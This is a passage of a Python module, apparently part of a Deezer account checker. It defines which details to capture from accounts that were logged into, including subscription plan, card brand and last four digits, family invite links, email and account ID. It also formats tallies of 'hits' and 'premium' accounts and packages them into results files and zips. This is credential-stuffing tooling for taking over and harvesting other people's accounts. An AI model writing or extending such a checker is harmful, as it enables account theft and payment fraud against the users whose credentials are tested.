                  "cookie session ok; getUserData ok")


def try_deezer_tv_login(code, accounts, session_factory=None):
    return {"ok": False, "verdict": "tv_not_proven",
            "detail": "Deezer has no TV code login here.",
            "tried": 0, "account": None}


CAPTURE_ROWS = [
    ("Membership", "membership"), ("Plan", "plan"),
    ("Offer", "offer_name"), ("Offer ID", "offer_id"),
    ("Status", "subscription_status"),
    ("Premium", "is_premium"), ("Plan active", "plan_active"),
    ("Expiry", "expiry"),
    ("Next payment date", "next_payment_date"),
    ("Days left", "days_left"), ("Auto-renew", "auto_renew"),
    ("On Hold", "on_hold"), ("Trial", "trial"),
    ("Price", "price"), ("Currency", "currency"),
    ("Payment", "payment_method"),
    ("Card brand", "card_brand"), ("Card last4", "card_last4"),
    ("Family", "family"), ("Family role", "family_role"),
    ("Family members", "family_members"),
    ("Members count", "family_members_count"),
    ("Max members", "family_max_members"),
    ("Free slots", "family_free_slots"),
    ("Family invite link", "family_invite_link"),
    ("Devices", "devices_count"),
    ("Lossless/HiFi", "lossless"),
    ("Explicit level", "explicit_level"),
    ("Username", "username"), ("Email", "email_masked"),
    ("Email verified", "email_verified"),
    ("Country", "country"), ("Language", "language"),
    ("Member since", "member_since"),
    ("Extra fields", "extra_fields"),
    ("Account ID", "account_id"),
    ("Login route", "login_route"),
    ("Live check", "live_check"), ("Checked at", "checked_at"),
]
_FREE_NA = {"expiry", "next_payment_date", "days_left",
            "auto_renew", "on_hold", "trial", "price",
            "currency", "payment_method", "card_brand",
            "card_last4", "family", "family_role",
            "family_members", "family_members_count",
            "family_max_members", "family_free_slots",
            "family_invite_link"}
_GROUPS = [
    ("Plan", "crown", "👑",
     ("membership", "plan", "offer_name", "offer_id",
      "subscription_status", "is_premium", "plan_active",
      "expiry", "next_payment_date", "days_left",
      "auto_renew", "on_hold", "trial", "price", "currency",
      "lossless")),
    ("Payment", "card", "💳",
     ("payment_method", "card_brand", "card_last4")),
    ("Family", "users", "👨‍👩‍👧",
     ("family", "family_role", "family_members",
      "family_members_count", "family_max_members",
      "family_free_slots", "family_invite_link")),
    ("Account", "user", "👤",
     ("username", "email_masked", "email_verified",
      "country", "language", "member_since", "devices_count",
      "explicit_level", "extra_fields", "account_id")),
    ("Check", "key", "🔑",
     ("login_route", "live_check", "checked_at")),
]


def plain_capture(cap, mailpass=None):
    return sc.plain_capture(cap, CAPTURE_ROWS, _FREE_NA, mailpass)


def format_deezer_card(cap, footer=None):
    return sc.format_card(SERVICE, EMOJI, cap, CAPTURE_ROWS,
                          _GROUPS, _FREE_NA, footer)


def format_deezer_failure(verdict, detail):
    return sc.format_failure(SERVICE, EMOJI, verdict, detail, CMD)


def format_deezer_progress(done, total, hits=0, premium=0,
                           free=0, failed=0, stage="checking",
                           skipped=0, elapsed_s=None,
                           last_hits=None, bad=None, errors=None,
                           on_hold=0, expired=0):
    return sc.format_progress(SERVICE, EMOJI, done, total, hits,
                              premium, free, failed, stage,
                              skipped, elapsed_s=elapsed_s,
                              last_hits=last_hits, bad=bad,
                              errors=errors, on_hold=on_hold,
                              expired=expired)


def format_deezer_summary(results, total, meta=None, stopped=None):
    return sc.format_summary(SERVICE, EMOJI, CMD, results,
                             total, meta, stopped)


def render_results_file(results, source_name="", meta=None,
                        stopped=None, total=None):
    return sc.render_results(SERVICE, CAPTURE_ROWS, _FREE_NA,
                             results, source_name, meta,
                             stopped, total)


def build_hits_zip(results, source_name=""):
    return sc.build_zip(SERVICE, CAPTURE_ROWS, _FREE_NA,
                        results, source_name)


def build_premium_zip(results, source_name=""):
    return sc.build_premium_zip(SERVICE, CAPTURE_ROWS,
                                _FREE_NA, results, source_name)
